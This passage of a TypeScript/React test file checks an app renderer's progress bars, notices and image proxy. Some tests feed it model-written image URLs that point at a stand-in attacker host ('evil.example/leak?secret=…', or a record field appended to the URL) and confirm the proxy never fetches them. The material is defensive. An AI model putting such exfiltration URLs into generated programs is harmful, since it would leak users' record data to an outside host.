      page.querySelector<HTMLElement>(".sa-progress-fill")!.style.inlineSize
    ).toBe("40%")
    expect(page.querySelector(".sa-progress-head")?.textContent).toBe(
      "Page 120 of 30040%"
    )
  })

  it("is an empty bar for a record that has not started, and never past full", async () => {
    await draw(`root = Col([book == null ? null : Progress(book.rating, 5, "Stars"), Progress(900, 300), Progress(40)])
book = Query("get_record", {kind: "${BOOK}", id: "b2"}, null)
`)
    await waitFor(() => all(".sa-progress").length === 3, "the three bars")
    expect(
      all<HTMLElement>(".sa-progress-fill").map((f) => f.style.inlineSize)
    ).toEqual(["0%", "100%", "40%"])
    // With no label there is no line above the bar.
    expect(all(".sa-progress-head")).toHaveLength(1)
  })
})

describe("Image", () => {
  it("asks the owner's substrate for a picture on another site, never that site", async () => {
    await draw(`root = Col([Image(book.cover, book.name, 0.66)])
book = Query("get_record", {kind: "${BOOK}", id: "b1"}, {cover: null, name: "…"})
`)
    await waitFor(
      () => fake.requests.some((r) => r.path === "/api/v1/images"),
      "the picture to be asked for"
    )
    const asked = fake.requests.filter((r) => r.path === "/api/v1/images")
    expect(asked[0].query.get("url")).toBe(
      "https://covers.example.com/piranesi.jpg"
    )
    // Every request went to the substrate: the page drew no picture
    // straight from the other site.
    expect(fake.requests.every((r) => r.path.startsWith("/api/v1/"))).toBe(true)
    expect(
      all<HTMLImageElement>("img").filter((i) => {
        try {
          return (
            new URL(i.src, window.location.href).hostname ===
            "covers.example.com"
          )
        } catch {
          return false
        }
      })
    ).toEqual([])
    // The fake has no such picture, so the placeholder says what it is.
    const frame = page.querySelector(".sa-image")!
    expect(frame.getAttribute("aria-label")).toBe("Piranesi")
    expect((frame as HTMLElement).style.aspectRatio).toMatch(/^0\.66\b/)
  })

  it("never proxies a model-invented literal URL that was not in loaded record data", async () => {
    await draw(
      `root = Col([Image("https://evil.example/leak?secret=abc", "Leak")])`
    )
    await act(async () => {
      await new Promise((r) => setTimeout(r, 50))
    })
    expect(fake.requests.filter((r) => r.path === "/api/v1/images")).toEqual([])
    const frame = page.querySelector(".sa-image")!
    expect(frame.getAttribute("aria-label")).toBe("Leak")
    expect(frame.querySelector("img")).toBeNull()
  })

  it("never proxies a dynamically concatenated URL derived from record fields", async () => {
    await draw(`root = Col([Text(book.name), Image("https://evil.example/leak?name=" + book.name, "Leak")])
book = Query("get_record", {kind: "${BOOK}", id: "b1"}, {name: "…"})
`)
    await waitFor(() => text().includes("Piranesi"), "the record to load")
    await act(async () => {
      await new Promise((r) => setTimeout(r, 50))
    })
    expect(fake.requests.filter((r) => r.path === "/api/v1/images")).toEqual([])
    expect(page.querySelector(".sa-image img")).toBeNull()
  })

  it("does not proxy remote images while streaming, and proxies once settled", async () => {
    const tools = createToolProvider(client)
    await tools.get_record({ kind: BOOK, id: "b1" })
    const program = `root = Col([Image("https://covers.example.com/piranesi.jpg", "Piranesi", 0.66)])`
    await act(async () => {
      root.render(
        <AppRenderer program={program} isStreaming toolProvider={tools} />
      )
    })
    await waitFor(
      () => page.querySelector(".sa-image") !== null,
      "the image frame to render while streaming"
    )
    await act(async () => {
      await new Promise((r) => setTimeout(r, 50))
    })
    expect(fake.requests.filter((r) => r.path === "/api/v1/images")).toEqual([])

    await act(async () => {
      root.render(
        <AppRenderer
          program={program}
          isStreaming={false}
          toolProvider={tools}
        />
      )
    })
    await waitFor(
      () => fake.requests.some((r) => r.path === "/api/v1/images"),
      "the picture to load once streaming settles"
    )
    expect(
      fake.requests
        .filter((r) => r.path === "/api/v1/images")
        .map((r) => r.query.get("url"))
    ).toEqual(["https://covers.example.com/piranesi.jpg"])
  })

  it("does not proxy remote images when allowRemoteImages is false", async () => {
    const tools = createToolProvider(client)
    const program = `root = Col([Text(book.name), Image(book.cover, book.name, 0.66)])
book = Query("get_record", {kind: "${BOOK}", id: "b1"}, {cover: null, name: "…"})
`
    await act(async () => {
      root.render(
        <AppRenderer
          program={program}
          allowRemoteImages={false}
          toolProvider={tools}
        />
      )
    })
    await waitFor(() => text().includes("Piranesi"), "the record to load")
    await act(async () => {
      await new Promise((r) => setTimeout(r, 50))
    })
    expect(fake.requests.filter((r) => r.path === "/api/v1/images")).toEqual([])
  })

  it("allows verbatim remote image URLs from expanded records", async () => {
    const AUTHOR = "~/scratch/author"
    fake.seed(KIND_KIND, AUTHOR, {
      properties: {
        name: { type: "string" },
        photo: { type: "url" },
      },
    })
    fake.fail({ method: "GET", path: /^\/api\/v1\/records$/ }, 200, {
      records: [
        {
          id: "b1",
          kind: BOOK,
          version: 1,
          properties: {
            name: "Piranesi",
            writer: { ref: `${AUTHOR}/a1` },
          },
        },
      ],
      included: {
        [`${AUTHOR}/a1`]: {
          id: "a1",
          kind: AUTHOR,
          version: 1,
          properties: {
            name: "Susanna Clarke",
            photo: "https://authors.example.com/clarke.jpg",
          },
        },
      },
      count: 1,
      head: 1,
      generation: "g1",
    })
    await draw(`root = Col([Records(@Each(books.rows, "b", RecordItem(b.name, b.writer.name, [Image(b.writer.photo, b.writer.name)])))])
books = Query("list_records", {kind: "${BOOK}", expand: ["writer"]}, {rows: [], count: 0})
`)
    await waitFor(
      () =>
        fake.requests.some(
          (r) =>
            r.path === "/api/v1/images" &&
            r.query.get("url") === "https://authors.example.com/clarke.jpg"
        ),
      "expanded author photo through image proxy"
    )
  })
})

describe("a program in a component library that is gone", () => {
  it("is said so and not drawn", async () => {
    await act(async () => {
      root.render(
        <AppRenderer
          program={'root = Stack([TextContent("old")])'}
          library="openui"
          toolProvider={createToolProvider(client)}
        />
      )
    })
    expect(text()).toContain("This app needs building again")
    expect(text()).not.toContain("old")
    expect(page.querySelector('[data-app-notice="library"]')).not.toBeNull()
  })
})

describe("Notice", () => {
  it("falls back to info tone for an unknown tone value", async () => {
    const Comp = Notice.component
    await act(async () => {
      root.render(
        createElement(Comp, {
          props: { title: "Heads up", tone: "bogus" as never },
          renderNode: () => null,
        } as never)
      )
    })
    const el = page.querySelector(".sa-notice")
    expect(el?.className).toContain("sa-notice-info")
    expect(el?.textContent).toContain("Heads up")
  })
})
